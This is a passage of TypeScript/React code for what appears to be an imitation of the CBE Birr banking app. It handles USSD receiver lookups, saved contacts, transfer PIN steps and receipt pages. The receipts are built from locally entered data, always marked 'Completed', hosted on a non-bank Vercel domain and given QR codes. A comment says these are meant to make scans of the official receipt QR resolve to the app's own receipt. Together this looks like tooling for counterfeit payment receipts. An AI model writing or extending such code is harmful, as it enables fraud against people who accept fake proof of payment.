        if ((err as any)?.name !== 'AbortError') {
          console.warn('Bank USSD polling error:', err);
        }
      }
    }, 300);
  };

  // Clear Step 6 USSD polling/timers if user navigates away from Step 6
  useEffect(() => {
    if (currentStep !== 6) {
      if (ussdTimeoutTimerRef.current) {
        clearTimeout(ussdTimeoutTimerRef.current);
        ussdTimeoutTimerRef.current = null;
      }
      if (ussdPollTimerRef.current) {
        clearInterval(ussdPollTimerRef.current);
        ussdPollTimerRef.current = null;
      }
      if (ussdDismissTimerRef.current) {
        clearTimeout(ussdDismissTimerRef.current);
        ussdDismissTimerRef.current = null;
      }
      if (ussdDialDelayTimerRef.current) {
        clearTimeout(ussdDialDelayTimerRef.current);
        ussdDialDelayTimerRef.current = null;
      }
      if (activeUssdContextRef.current === 'cbe_account') {
        activeUssdContextRef.current = null;
      }
      const resetTimer = setTimeout(() => {
        setIsResolvingUssdReceiver(false);
      }, 0);
      return () => clearTimeout(resetTimer);
    }
  }, [currentStep]);

  // Clear Step 15 Phone USSD polling/timers if user navigates away from Step 15
  useEffect(() => {
    if (currentStep !== 15) {
      if (phoneUssdTimeoutTimerRef.current) {
        clearTimeout(phoneUssdTimeoutTimerRef.current);
        phoneUssdTimeoutTimerRef.current = null;
      }
      if (phoneUssdPollTimerRef.current) {
        clearInterval(phoneUssdPollTimerRef.current);
        phoneUssdPollTimerRef.current = null;
      }
      if (phoneUssdDismissTimerRef.current) {
        clearTimeout(phoneUssdDismissTimerRef.current);
        phoneUssdDismissTimerRef.current = null;
      }
      if (phoneUssdDialDelayTimerRef.current) {
        clearTimeout(phoneUssdDialDelayTimerRef.current);
        phoneUssdDialDelayTimerRef.current = null;
      }
      if (activeUssdContextRef.current === 'phone_number') {
        activeUssdContextRef.current = null;
      }
      const resetTimer = setTimeout(() => {
        setIsResolvingPhoneUssdReceiver(false);
      }, 0);
      return () => clearTimeout(resetTimer);
    }
  }, [currentStep]);

  // Clear Step 16 Bank USSD polling/timers if user navigates away from Step 16
  useEffect(() => {
    if (currentStep !== 16) {
      if (bankUssdTimeoutTimerRef.current) {
        clearTimeout(bankUssdTimeoutTimerRef.current);
        bankUssdTimeoutTimerRef.current = null;
      }
      if (bankUssdPollTimerRef.current) {
        clearInterval(bankUssdPollTimerRef.current);
        bankUssdPollTimerRef.current = null;
      }
      if (bankUssdDismissTimerRef.current) {
        clearTimeout(bankUssdDismissTimerRef.current);
        bankUssdDismissTimerRef.current = null;
      }
      if (bankUssdDialDelayTimerRef.current) {
        clearTimeout(bankUssdDialDelayTimerRef.current);
        bankUssdDialDelayTimerRef.current = null;
      }
      if (activeUssdContextRef.current === 'other_banks') {
        activeUssdContextRef.current = null;
      }
      const resetTimer = setTimeout(() => {
        setIsResolvingBankUssdReceiver(false);
      }, 0);
      return () => clearTimeout(resetTimer);
    }
  }, [currentStep]);

  // Clear Step 17 Wallet USSD polling/timers if user navigates away from Step 17
  useEffect(() => {
    if (currentStep !== 17) {
      if (walletUssdTimeoutTimerRef.current) {
        clearTimeout(walletUssdTimeoutTimerRef.current);
        walletUssdTimeoutTimerRef.current = null;
      }
      if (walletUssdPollTimerRef.current) {
        clearInterval(walletUssdPollTimerRef.current);
        walletUssdPollTimerRef.current = null;
      }
      if (walletUssdDismissTimerRef.current) {
        clearTimeout(walletUssdDismissTimerRef.current);
        walletUssdDismissTimerRef.current = null;
      }
      if (walletUssdDialDelayTimerRef.current) {
        clearTimeout(walletUssdDialDelayTimerRef.current);
        walletUssdDialDelayTimerRef.current = null;
      }
      if (activeUssdContextRef.current === 'other_wallets') {
        activeUssdContextRef.current = null;
      }
      const resetTimer = setTimeout(() => {
        setIsResolvingWalletUssdReceiver(false);
      }, 0);
      return () => clearTimeout(resetTimer);
    }
  }, [currentStep]);

  // Direct injection listener for Android WebView evaluateJavascript (routed strictly to active USSD screen)
  useEffect(() => {
    const getActiveTarget = (): 'cbe_account' | 'phone_number' | 'other_banks' | 'other_wallets' => {
      if (activeUssdContextRef.current) return activeUssdContextRef.current;
      if (currentStepRef.current === 17) return 'other_wallets';
      if (currentStepRef.current === 16) return 'other_banks';
      return currentStepRef.current === 15 ? 'phone_number' : 'cbe_account';
    };

    if (typeof window !== 'undefined') {
      (window as any).onUssdCancelled = () => {
        cancelCbeUssdResolution();
        cancelPhoneUssdResolution();
        cancelBankUssdResolution();
        cancelWalletUssdResolution();
      };

      (window as any).onUssdError = (reason?: string) => {
        const target = getActiveTarget();
        const msg = typeof reason === 'string' ? reason.trim() : '';
        if (target === 'other_wallets') {
          cancelWalletUssdResolution();
          if (msg) setWalletTransferError(msg);
        } else if (target === 'other_banks') {
          cancelBankUssdResolution();
          if (msg) setBankTransferError(msg);
        } else if (target === 'phone_number') {
          cancelPhoneUssdResolution();
          if (msg) setPhoneTransferError(msg);
        } else {
          cancelCbeUssdResolution();
          if (msg) setTransferError(msg);
        }
      };

      (window as any).onReceiverNameReceived = (data: any) => {
        let name = '';

        if (typeof data === 'string') {
          name = data;
        } else if (data && typeof data === 'object') {
          name = data.name || data.receiverName || '';
        }

        if (name && name.trim() === '__CBE_USSD_CANCELLED__') {
          cancelCbeUssdResolution();
          cancelPhoneUssdResolution();
          cancelBankUssdResolution();
          cancelWalletUssdResolution();
          return;
        }

        if (name && name.trim()) {
          const target = getActiveTarget();
          if (target === 'other_wallets') {
            completeWalletUssdResolution(name, 850);
          } else if (target === 'other_banks') {
            completeBankUssdResolution(name, 850);
          } else if (target === 'phone_number') {
            completePhoneUssdResolution(name, 850);
          } else {
            completeUssdResolution(name, 850);
          }
        }
      };

      (window as any).setReceiverNameDirectly = (nameStr: string) => {
        if (nameStr && nameStr.trim() === '__CBE_USSD_CANCELLED__') {
          cancelCbeUssdResolution();
          cancelPhoneUssdResolution();
          cancelBankUssdResolution();
          cancelWalletUssdResolution();
          return;
        }
        if (nameStr && nameStr.trim()) {
          const target = getActiveTarget();
          if (target === 'other_wallets') {
            completeWalletUssdResolution(nameStr, 850);
          } else if (target === 'other_banks') {
            completeBankUssdResolution(nameStr, 850);
          } else if (target === 'phone_number') {
            completePhoneUssdResolution(nameStr, 850);
          } else {
            completeUssdResolution(nameStr, 850);
          }
        }
      };

      (window as any).onUssdCompleted = (nameStr?: string) => {
        if (nameStr && nameStr.trim() === '__CBE_USSD_CANCELLED__') {
          cancelCbeUssdResolution();
          cancelPhoneUssdResolution();
          cancelBankUssdResolution();
          cancelWalletUssdResolution();
          return;
        }
        const target = getActiveTarget();
        if (nameStr && nameStr.trim()) {
          if (target === 'other_wallets') {
            completeWalletUssdResolution(nameStr, 800);
          } else if (target === 'other_banks') {
            completeBankUssdResolution(nameStr, 800);
          } else if (target === 'phone_number') {
            completePhoneUssdResolution(nameStr, 800);
          } else {
            completeUssdResolution(nameStr, 800);
          }
          return;
        }
        if (target === 'other_wallets') {
          if (hasResolvedWalletUssdNameRef.current) {
            if (walletUssdPollTimerRef.current) {
              clearInterval(walletUssdPollTimerRef.current);
              walletUssdPollTimerRef.current = null;
            }
            if (walletUssdDismissTimerRef.current) {
              clearTimeout(walletUssdDismissTimerRef.current);
            }
            walletUssdDismissTimerRef.current = setTimeout(() => {
              if (typeof window !== 'undefined' && (window as any).Android?.hideLoadingOverlay) {
                try {
                  (window as any).Android.hideLoadingOverlay();
                } catch {}
              }
              setIsResolvingWalletUssdReceiver(false);
              if (activeUssdContextRef.current === 'other_wallets') {
                activeUssdContextRef.current = null;
              }
              walletUssdDismissTimerRef.current = null;
              restoreTransferAmountKeyboard('other_wallets');
            }, 600);
          }
          return;
        }
        if (target === 'other_banks') {
          if (hasResolvedBankUssdNameRef.current) {
            if (bankUssdPollTimerRef.current) {
              clearInterval(bankUssdPollTimerRef.current);
              bankUssdPollTimerRef.current = null;
            }
            if (bankUssdDismissTimerRef.current) {
              clearTimeout(bankUssdDismissTimerRef.current);
            }
            bankUssdDismissTimerRef.current = setTimeout(() => {
              if (typeof window !== 'undefined' && (window as any).Android?.hideLoadingOverlay) {
                try {
                  (window as any).Android.hideLoadingOverlay();
                } catch {}
              }
              setIsResolvingBankUssdReceiver(false);
              if (activeUssdContextRef.current === 'other_banks') {
                activeUssdContextRef.current = null;
              }
              bankUssdDismissTimerRef.current = null;
              restoreTransferAmountKeyboard('other_banks');
            }, 600);
          }
          return;
        }
        if (target === 'phone_number') {
          if (hasResolvedPhoneUssdNameRef.current) {
            if (phoneUssdPollTimerRef.current) {
              clearInterval(phoneUssdPollTimerRef.current);
              phoneUssdPollTimerRef.current = null;
            }
            if (phoneUssdDismissTimerRef.current) {
              clearTimeout(phoneUssdDismissTimerRef.current);
            }
            phoneUssdDismissTimerRef.current = setTimeout(() => {
              if (typeof window !== 'undefined' && (window as any).Android?.hideLoadingOverlay) {
                try {
                  (window as any).Android.hideLoadingOverlay();
                } catch {}
              }
              setIsResolvingPhoneUssdReceiver(false);
              if (activeUssdContextRef.current === 'phone_number') {
                activeUssdContextRef.current = null;
              }
              phoneUssdDismissTimerRef.current = null;
              restoreTransferAmountKeyboard('phone_number');
            }, 600);
          }
          return;
        }

        // Only dismiss if a receiver name has already been placed into the field
        if (hasResolvedUssdNameRef.current) {
          if (ussdPollTimerRef.current) {
            clearInterval(ussdPollTimerRef.current);
            ussdPollTimerRef.current = null;
          }
          if (ussdDismissTimerRef.current) {
            clearTimeout(ussdDismissTimerRef.current);
          }
          ussdDismissTimerRef.current = setTimeout(() => {
            if (typeof window !== 'undefined' && (window as any).Android?.hideLoadingOverlay) {
              try {
                (window as any).Android.hideLoadingOverlay();
              } catch {}
            }
            setIsResolvingUssdReceiver(false);
            if (activeUssdContextRef.current === 'cbe_account') {
              activeUssdContextRef.current = null;
            }
            ussdDismissTimerRef.current = null;
            restoreTransferAmountKeyboard('cbe_account');
          }, 600);
        }
      };

      (window as any).onUssdOverlayHidden = () => {
        if (currentStepRef.current === 6) {
          restoreTransferAmountKeyboard('cbe_account');
        } else if (currentStepRef.current === 15) {
          restoreTransferAmountKeyboard('phone_number');
        } else if (currentStepRef.current === 16) {
          restoreTransferAmountKeyboard('other_banks');
        } else if (currentStepRef.current === 17) {
          restoreTransferAmountKeyboard('other_wallets');
        }
      };
    }
    return () => {
      if (ussdTimeoutTimerRef.current) clearTimeout(ussdTimeoutTimerRef.current);
      if (phoneUssdTimeoutTimerRef.current) clearTimeout(phoneUssdTimeoutTimerRef.current);
      if (bankUssdTimeoutTimerRef.current) clearTimeout(bankUssdTimeoutTimerRef.current);
      if (walletUssdTimeoutTimerRef.current) clearTimeout(walletUssdTimeoutTimerRef.current);
      if (ussdPollTimerRef.current) clearInterval(ussdPollTimerRef.current);
      if (ussdDismissTimerRef.current) clearTimeout(ussdDismissTimerRef.current);
      if (ussdDialDelayTimerRef.current) clearTimeout(ussdDialDelayTimerRef.current);
      if (phoneUssdPollTimerRef.current) clearInterval(phoneUssdPollTimerRef.current);
      if (phoneUssdDismissTimerRef.current) clearTimeout(phoneUssdDismissTimerRef.current);
      if (phoneUssdDialDelayTimerRef.current) clearTimeout(phoneUssdDialDelayTimerRef.current);
      if (bankUssdPollTimerRef.current) clearInterval(bankUssdPollTimerRef.current);
      if (bankUssdDismissTimerRef.current) clearTimeout(bankUssdDismissTimerRef.current);
      if (bankUssdDialDelayTimerRef.current) clearTimeout(bankUssdDialDelayTimerRef.current);
      if (walletUssdPollTimerRef.current) clearInterval(walletUssdPollTimerRef.current);
      if (walletUssdDismissTimerRef.current) clearTimeout(walletUssdDismissTimerRef.current);
      if (walletUssdDialDelayTimerRef.current) clearTimeout(walletUssdDialDelayTimerRef.current);
      if (ussdAbortControllerRef.current) {
        try { ussdAbortControllerRef.current.abort(); } catch {}
      }
      if (phoneUssdAbortControllerRef.current) {
        try { phoneUssdAbortControllerRef.current.abort(); } catch {}
      }
      if (bankUssdAbortControllerRef.current) {
        try { bankUssdAbortControllerRef.current.abort(); } catch {}
      }
      if (walletUssdAbortControllerRef.current) {
        try { walletUssdAbortControllerRef.current.abort(); } catch {}
      }
    };
  }, [
    completeUssdResolution,
    completePhoneUssdResolution,
    completeBankUssdResolution,
    completeWalletUssdResolution,
    cancelCbeUssdResolution,
    cancelPhoneUssdResolution,
    cancelBankUssdResolution,
    cancelWalletUssdResolution,
    restoreTransferAmountKeyboard,
  ]);

  // Persist active receipt to localStorage & backend store when viewing Receipt (Step 8), Official Receipt (Step 9), or Tx Detail (Step 10)
  // so scanning the untouched original PNG QR code (https://cbepay1.cbe.com.et/aureceipt?TID=DJM51SKYIQ3&PH=251959754788)
  // always resolves to the live active transaction receipt.
  useEffect(() => {
    if (typeof window === 'undefined') return;
    if (currentStep !== 8 && currentStep !== 9 && currentStep !== 10) return;

    const activeTx = selectedTx || (transactions.length > 0 ? transactions[0] : null);
    if (!activeTx && !transactionRef) return;

    const hasSavedTxDetails = Boolean(activeTx && activeTx.ref && activeTx.account);
    const isPhone = hasSavedTxDetails
      ? Boolean(
          activeTx?.account &&
            (activeTx.account.startsWith('09') || activeTx.account.startsWith('07')) &&
            !activeTx?.bank
        )
      : transferSource === 'phone_number' ||
        Boolean(activeTx?.account && (activeTx.account.startsWith('09') || activeTx.account.startsWith('07')));
    const currentRef = activeTx?.ref || activeTx?.orderId || transactionRef || '';
    const currentAcc = userAccount || phoneNumber || '';
    const currentAmt = (parseFloat(activeTx?.amount ? String(activeTx.amount) : (isPhone ? phoneSendAmount : sendAmount)) || 0).toFixed(2);
    const currentDate = activeTx?.date || transactionIsoDate || transactionDate || '';
    const currentRec = activeTx?.account || (isPhone ? phoneReceiverNumber : receiverAccount) || '';
    const currentName =
      activeTx?.receiverName ||
      (hasSavedTxDetails ? '' : isPhone ? (phoneReceiverName || '') : (displayReceiverName || '')) ||
      '';
    const currentUser = userName || 'CBEBirr Customer';
    const currentBank = hasSavedTxDetails
      ? activeTx?.bank || undefined
      : activeTx?.bank ||
        (transferSource === 'other_banks' && selectedBank
          ? selectedBank.name
          : transferSource === 'other_wallets' && selectedWallet
            ? selectedWallet.name
            : undefined);
    const currentReason = activeTx?.reason
      ? activeTx.reason
      : (currentBank
        ? 'Customer transfer to other banks via IPS'
        : (activeTx?.title
          ? ((activeTx.title === 'Bank Transfer' || activeTx.title === 'Wallet Transfer') ? 'Customer transfer to other banks via IPS' : 'Customer transfer to CBE account')
          : (isPhone ? (phoneReason || 'Wallet Transfer') : (sendReason || 'Customer transfer to CBE account'))));
    const hasFeeCandidate = Boolean(currentBank) || Boolean(activeTx?.serviceCharge && parseFloat(String(activeTx.serviceCharge)) > 0) || Boolean(activeTx?.title?.includes('Wallet'));
    const fallbackFeeCalc = hasFeeCandidate ? calculateTransferFees(parseFloat(currentAmt) || 10) : null;
    const currentFee = activeTx?.serviceCharge ? String(activeTx.serviceCharge) : (fallbackFeeCalc ? fallbackFeeCalc.serviceCharge.toString() : undefined);
    const currentVat = activeTx?.vat ? String(activeTx.vat) : (fallbackFeeCalc ? fallbackFeeCalc.taxAmount.toString() : undefined);
    const currentTotalPaid = activeTx?.totalPaidAmount ? String(activeTx.totalPaidAmount) : (fallbackFeeCalc ? fallbackFeeCalc.totalDeductions.toFixed(2) : undefined);

    const receiptSaveObj = {
      ref: currentRef,
      amt: currentAmt,
      date: currentDate,
      rec: currentRec,
      name: currentName,
      user: currentUser,
      acc: currentAcc,
      reason: currentReason,
      status: 'Completed',
      orderId: activeTx?.orderId || currentRef,
      bank: currentBank,
      creditAccountType: activeTx?.creditAccountType,
      serviceCharge: currentFee,
      vat: currentVat,
      totalPaidAmount: currentTotalPaid,
    };

    const payloadJson = JSON.stringify(receiptSaveObj);
    try {
      const currentTid8 = generate8CharTxnId(currentRef);
      localStorage.setItem(`cbe_receipt_${currentRef}`, payloadJson);
      if (currentTid8 && currentTid8 !== currentRef) {
        localStorage.setItem(`cbe_receipt_${currentTid8}`, payloadJson);
      }
      localStorage.setItem('cbe_receipt_latest', payloadJson);
    } catch {}

    const qrBaseOrigin = getShortQrBaseUrl();
    void persistReceiptReliably(receiptSaveObj, qrBaseOrigin);
  }, [
    currentStep,
    selectedTx,
    transactions,
    transactionRef,
    userAccount,
    phoneNumber,
    sendAmount,
    phoneSendAmount,
    transactionDate,
    transactionIsoDate,
    receiverAccount,
    phoneReceiverNumber,
    displayReceiverName,
    phoneReceiverName,
    userName,
    sendReason,
    phoneReason,
    transferSource,
    selectedBank,
    selectedWallet,
    calculateTransferFees,
  ]);

  const activeReceiptRef = useMemo(() => {
    const activeTx = selectedTx || (transactions.length > 0 ? transactions[0] : null);
    return activeTx?.ref || activeTx?.orderId || transactionRef || 'DL701XZ7HKC';
  }, [selectedTx, transactions, transactionRef]);

  const activeQrTargetUrl = useMemo(() => {
    const base = isStorageHydrated ? getShortQrBaseUrl() : 'https://paycbebirrcom.vercel.app';
    return `${base}/r/${encodeURIComponent(activeReceiptRef)}`;
  }, [activeReceiptRef, isStorageHydrated]);

  const receiptQrDataUrl = useMemo(() => {
    if (currentStep !== 8 && currentStep !== 9) return '';
    return generateStyledQrDataUrl(activeQrTargetUrl);
  }, [currentStep, activeQrTargetUrl]);

  const officialReceiptQrDataUrl =
    officialReceiptQrState.target === activeQrTargetUrl ? officialReceiptQrState.dataUrl : '';

  useEffect(() => {
    if (currentStep !== 8 && currentStep !== 9 && currentStep !== 10) return;
    let active = true;
    const targetSnapshot = activeQrTargetUrl;
    generateMatchedSquareQrDataUrl(targetSnapshot, 240)
      .then((data) => {
        if (active) setOfficialReceiptQrState({ target: targetSnapshot, dataUrl: data });
      })
      .catch(() => {});
    return () => {
      active = false;
    };
  }, [currentStep, activeQrTargetUrl]);

  const launchExternalBrowserUrl = useCallback((rawUrl: string) => {
    if (typeof window === 'undefined') return;
    const cleanUrl = String(rawUrl || '').trim();
    if (!cleanUrl || !/^https?:\/\//i.test(cleanUrl)) return;
    try {
      const androidBridge = (window as unknown as { Android?: { openExternalUrl?: (url: string) => boolean } }).Android;
      if (androidBridge && typeof androidBridge.openExternalUrl === 'function') {
        if (androidBridge.openExternalUrl(cleanUrl)) return;
      }
    } catch {}
    const isHtmlPageUrl = cleanUrl.includes('brand=dashen') || cleanUrl.includes('view=html');
    if (!isHtmlPageUrl) {
      try {
        window.location.assign(cleanUrl);
        return;
      } catch {}
    }
    try {
      const a = document.createElement('a');
      a.href = cleanUrl;
      a.target = '_blank';
      a.rel = 'noopener noreferrer';
      document.body.appendChild(a);
      a.click();
      document.body.removeChild(a);
    } catch {}
  }, []);

  const persistReceiptAndBuildUrl = useCallback(async (txOverride?: TransactionItem | null): Promise<string> => {
    const activeTx = txOverride || selectedTx || (transactions.length > 0 ? transactions[0] : null);
    const hasSavedTxDetails = Boolean(activeTx && activeTx.ref && activeTx.account);
    const isPhone = hasSavedTxDetails
      ? Boolean(
          activeTx?.account &&
            (activeTx.account.startsWith('09') || activeTx.account.startsWith('07')) &&
            !activeTx?.bank
        )
      : transferSource === 'phone_number' ||
        Boolean(activeTx?.account && (activeTx.account.startsWith('09') || activeTx.account.startsWith('07')));
    const currentRef = activeTx?.ref || activeTx?.orderId || transactionRef || 'DL701XZ7HKC';
    const currentAcc = userAccount || phoneNumber || '';
    const currentAmt = (parseFloat(activeTx?.amount ? String(activeTx.amount) : (isPhone ? phoneSendAmount : sendAmount)) || 0).toFixed(2);
    const currentDate = activeTx?.date || transactionIsoDate || transactionDate || '';
    const currentRec = activeTx?.account || (isPhone ? phoneReceiverNumber : receiverAccount) || '';
    const currentName =
      activeTx?.receiverName ||
      (hasSavedTxDetails ? '' : isPhone ? (phoneReceiverName || '') : (displayReceiverName || '')) ||
      '';
    const currentUser = userName || 'CBEBirr Customer';
    const currentBank = hasSavedTxDetails
      ? activeTx?.bank || undefined
      : activeTx?.bank ||
        (transferSource === 'other_banks' && selectedBank
          ? selectedBank.name
          : transferSource === 'other_wallets' && selectedWallet
            ? selectedWallet.name
            : undefined);
    const currentReason = activeTx?.reason
      ? activeTx.reason
      : currentBank
        ? 'Customer transfer to other banks via IPS'
        : activeTx?.title
          ? activeTx.title === 'Bank Transfer' || activeTx.title === 'Wallet Transfer'
            ? 'Customer transfer to other banks via IPS'
            : 'Customer transfer to CBE account'
          : isPhone
            ? phoneReason || 'Wallet Transfer'
            : sendReason || 'Customer transfer to CBE account';
    const hasFeeCandidate =
      Boolean(currentBank) ||
      Boolean(activeTx?.serviceCharge && parseFloat(String(activeTx.serviceCharge)) > 0) ||
      Boolean(activeTx?.title?.includes('Wallet'));
    const fallbackFeeCalc = hasFeeCandidate ? calculateTransferFees(parseFloat(currentAmt) || 10) : null;
    const currentFee = activeTx?.serviceCharge
      ? String(activeTx.serviceCharge)
      : fallbackFeeCalc
        ? fallbackFeeCalc.serviceCharge.toString()
        : undefined;
    const currentVat = activeTx?.vat
      ? String(activeTx.vat)
      : fallbackFeeCalc
        ? fallbackFeeCalc.taxAmount.toString()
        : undefined;
    const currentTotalPaid = activeTx?.totalPaidAmount
      ? String(activeTx.totalPaidAmount)
      : fallbackFeeCalc
        ? fallbackFeeCalc.totalDeductions.toFixed(2)
        : undefined;

    const receiptSaveObj = {
      ref: currentRef,
      amt: currentAmt,
      date: currentDate,
      rec: currentRec,
      name: currentName,
      user: currentUser,
      acc: currentAcc,
      reason: currentReason,
      status: 'Completed',
      orderId: activeTx?.orderId || currentRef,
      bank: currentBank,
      creditAccountType: activeTx?.creditAccountType,
      serviceCharge: currentFee,
      vat: currentVat,
      totalPaidAmount: currentTotalPaid,
    };

    const payloadJson = JSON.stringify(receiptSaveObj);
    try {
      const currentTid8 = generate8CharTxnId(currentRef);
      localStorage.setItem(`cbe_receipt_${currentRef}`, payloadJson);
      if (currentTid8 && currentTid8 !== currentRef) {
        localStorage.setItem(`cbe_receipt_${currentTid8}`, payloadJson);
      }
      localStorage.setItem('cbe_receipt_latest', payloadJson);
    } catch {}

    const qrBaseOrigin = isStorageHydrated ? getShortQrBaseUrl() : 'https://paycbebirrcom.vercel.app';
    let browserBaseOrigin = qrBaseOrigin;
    if (typeof window !== 'undefined' && window.location?.origin) {
      const locOrigin = window.location.origin;
      if (
        locOrigin.startsWith('http') &&
        !locOrigin.includes('appassets.androidplatform.net') &&
        !locOrigin.includes('file:')
      ) {
        browserBaseOrigin = locOrigin.replace(/\/$/, '');
      }
    }
    const cleanQrUrl = `${browserBaseOrigin}/r/${encodeURIComponent(currentRef)}`;
    void persistReceiptReliably(receiptSaveObj, qrBaseOrigin, 1800).catch(() => false);
    if (browserBaseOrigin !== qrBaseOrigin) {
      void persistReceiptReliably(receiptSaveObj, browserBaseOrigin, 1500).catch(() => false);
    }

    const fallbackParams = new URLSearchParams();
    fallbackParams.set('TID', currentRef);
    fallbackParams.set('orderId', activeTx?.orderId || currentRef);
    if (currentAmt) fallbackParams.set('amt', currentAmt);
    if (currentRec) fallbackParams.set('rec', currentRec);
    if (currentName) fallbackParams.set('name', currentName);
    if (currentUser) fallbackParams.set('user', currentUser);
    if (currentAcc) fallbackParams.set('acc', currentAcc);
    if (currentDate) fallbackParams.set('date', currentDate);
    if (currentReason) fallbackParams.set('reason', currentReason);
    if (currentBank) fallbackParams.set('bank', currentBank);
    if (currentFee && parseFloat(currentFee) > 0) fallbackParams.set('fee', currentFee);
    if (currentVat && parseFloat(currentVat) > 0) fallbackParams.set('vat', currentVat);
    if (currentTotalPaid) fallbackParams.set('totalPaid', currentTotalPaid);
    return `${cleanQrUrl}?${fallbackParams.toString()}`;
  }, [
    selectedTx,
    transactions,
    transactionRef,
    userAccount,
    phoneNumber,
    sendAmount,
    phoneSendAmount,
    transactionDate,
    transactionIsoDate,
    receiverAccount,
    phoneReceiverNumber,
    displayReceiverName,
    phoneReceiverName,
    userName,
    sendReason,
    phoneReason,
    transferSource,
    selectedBank,
    selectedWallet,
    calculateTransferFees,
    isStorageHydrated,
  ]);

  const openOfficialReceiptWithLoading = useCallback((_backStep: ScreenStep = 8) => {
    if (isOpeningOfficialReceipt) return;
    const targetTx = selectedTx || (transactions.length > 0 ? transactions[0] : null);
    if (!selectedTx && targetTx) {
      setSelectedTx(targetTx);
    }
    if (officialReceiptLoadingTimerRef.current) {
      clearTimeout(officialReceiptLoadingTimerRef.current);
    }
    const seq = ++officialReceiptRequestSeqRef.current;
    setIsOpeningOfficialReceipt(true);
    const savePromise = persistReceiptAndBuildUrl(targetTx);
    officialReceiptLoadingTimerRef.current = setTimeout(() => {
      officialReceiptLoadingTimerRef.current = null;
      void savePromise.then((browserUrl) => {
        if (officialReceiptRequestSeqRef.current !== seq) return;
        setIsOpeningOfficialReceipt(false);
        launchExternalBrowserUrl(browserUrl);
      });
    }, 3000);
  }, [isOpeningOfficialReceipt, selectedTx, transactions, persistReceiptAndBuildUrl, launchExternalBrowserUrl]);

  const openOfficialReceiptDirectlyInBrowser = useCallback(async (txOverride?: TransactionItem | null) => {
    if (isOpeningStep10ReceiptRef.current) return;
    isOpeningStep10ReceiptRef.current = true;
    try {
      const browserUrl = await persistReceiptAndBuildUrl(txOverride);
      launchExternalBrowserUrl(browserUrl);
    } finally {
      isOpeningStep10ReceiptRef.current = false;
    }
  }, [persistReceiptAndBuildUrl, launchExternalBrowserUrl]);

  const handleStartAddReceiver = () => {
    setEditingReceiverId(null);
    setModalAccNum('');
    setModalAccName('');
    setModalFormError('');
    setIsAddingNewReceiver(true);
  };

  const handleStartEditReceiver = (r: SavedReceiver) => {
    setEditingReceiverId(r.id);
    setModalAccNum(r.accountNumber);
    setModalAccName(r.accountName);
    setModalFormError('');
    setIsAddingNewReceiver(false);
  };

  const handleSaveReceiver = () => {
    const isPhoneContext = currentStep === 15 || transferSource === 'phone_number';
    setModalFormError('');
    const cleanNum = modalAccNum.trim().replace(/\D/g, '');
    const cleanName = modalAccName.trim();
    if (isPhoneContext) {
      if (!cleanNum || cleanNum.length < 9) {
        setModalFormError('እባክዎ ትክክለኛ የስልክ ቁጥር ያስገቡ (09... ወይም 07...)');
        return;
      }
    } else {
      if (!cleanNum || cleanNum.length < 10) {
        setModalFormError('እባክዎ ትክክለኛ የ 13 ዲጂት CBE ሂሳብ ቁጥር ያስገቡ');
        return;
      }
    }
    if (!cleanName) {
      setModalFormError('እባክዎ የተቀባይ ስም ያስገቡ (Receiver name required)');
      return;
    }

    if (isPhoneContext) {
      if (editingReceiverId) {
        const updated = savedPhoneReceivers.map((item) =>
          item.id === editingReceiverId
            ? { ...item, accountNumber: cleanNum, accountName: cleanName }
            : item
        );
        persistPhoneReceivers(updated);
        setEditingReceiverId(null);
        setReceiptToast('ስልክ ቁጥር ተስተካክሏል (Contact updated)');
      } else {
        const newRec: SavedReceiver = {
          id: `phone-rec-${Date.now()}`,
          accountNumber: cleanNum,
          accountName: cleanName,
        };
        persistPhoneReceivers([newRec, ...savedPhoneReceivers]);
        setIsAddingNewReceiver(false);
        setReceiptToast('ስልክ ቁጥር ተመዝግቧል (Contact saved)');
      }
    } else {
      if (editingReceiverId) {
        const updated = savedAccountReceivers.map((item) =>
          item.id === editingReceiverId
            ? { ...item, accountNumber: cleanNum, accountName: cleanName }
            : item
        );
        persistAccountReceivers(updated);
        setEditingReceiverId(null);
        setReceiptToast('የሂሳብ ቁጥር ተስተካክሏል (Account updated)');
      } else {
        const newRec: SavedReceiver = {
          id: `acc-rec-${Date.now()}`,
          accountNumber: cleanNum,
          accountName: cleanName,
        };
        persistAccountReceivers([newRec, ...savedAccountReceivers]);
        setIsAddingNewReceiver(false);
        setReceiptToast('የሂሳብ ቁጥር ተመዝግቧል (Account saved)');
      }
    }
    setTimeout(() => setReceiptToast(''), 2000);
    setModalAccNum('');
    setModalAccName('');
  };

  const handleDeleteReceiver = (id: string) => {
    const isPhoneContext = currentStep === 15 || transferSource === 'phone_number';
    if (isPhoneContext) {
      const updated = savedPhoneReceivers.filter((item) => item.id !== id);
      persistPhoneReceivers(updated);
    } else {
      const updated = savedAccountReceivers.filter((item) => item.id !== id);
      persistAccountReceivers(updated);
    }
    if (editingReceiverId === id) {
      setEditingReceiverId(null);
      setModalAccNum('');
      setModalAccName('');
    }
    setReceiptToast('ተቀባይ ተሰርዟል (Receiver deleted)');
    setTimeout(() => setReceiptToast(''), 2000);
  };

  const handleSelectReceiver = (r: SavedReceiver) => {
    if (currentStep === 15 || transferSource === 'phone_number') {
      setPhoneReceiverNumber(r.accountNumber);
      setPhoneReceiverName(r.accountName);
      hasTriggeredUssdForPhoneRef.current = true;
      hasResolvedPhoneUssdNameRef.current = true;
      if (phoneTransferError) setPhoneTransferError('');
    } else {
      setReceiverAccount(r.accountNumber);
      setCustomVerifiedReceiverName(r.accountName);
      hasTriggeredUssdForAccountRef.current = true;
      hasResolvedUssdNameRef.current = true;
      if (transferError) setTransferError('');
    }
    setIsReceiversModalOpen(false);
  };

  // Step 7: PIN Authentication for Transfer
  const handleProceedToTransferPin = () => {
    setTransferError('');
    if (!receiverAccount.trim()) {
      setTransferError('እባክዎ የተቀባይ የሂሳብ ቁጥር ያስገቡ (Please enter Receiver Account)');
      return;
    }
    const amt = parseFloat(sendAmount) || 0;
    if (amt <= 0) {
      setTransferError('እባክዎ ትክክለኛ የገንዘብ መጠን ያስገቡ (Please enter a valid amount)');
      return;
    }
    if (balance < amt) {
      setTransferError(`ቀሪ ሂሳብዎ በቂ አይደለም (አሁን ያለው: ${formatAmount(balance)} ETB)`);
      return;
    }
    setTransferSource('cbe_account');
    setTransferPin('');
    setCurrentStep(7);
  };

  const handleProceedToBankTransferPin = () => {
    setBankTransferError('');
    if (!selectedBank) {
      setBankTransferError('እባክዎ መጀመሪያ ባንክ ይምረጡ (Please select a destination bank first)');
      return;
    }
    const cleanAcc = bankAccountNumber.trim();
    if (!cleanAcc || cleanAcc.length < 5) {
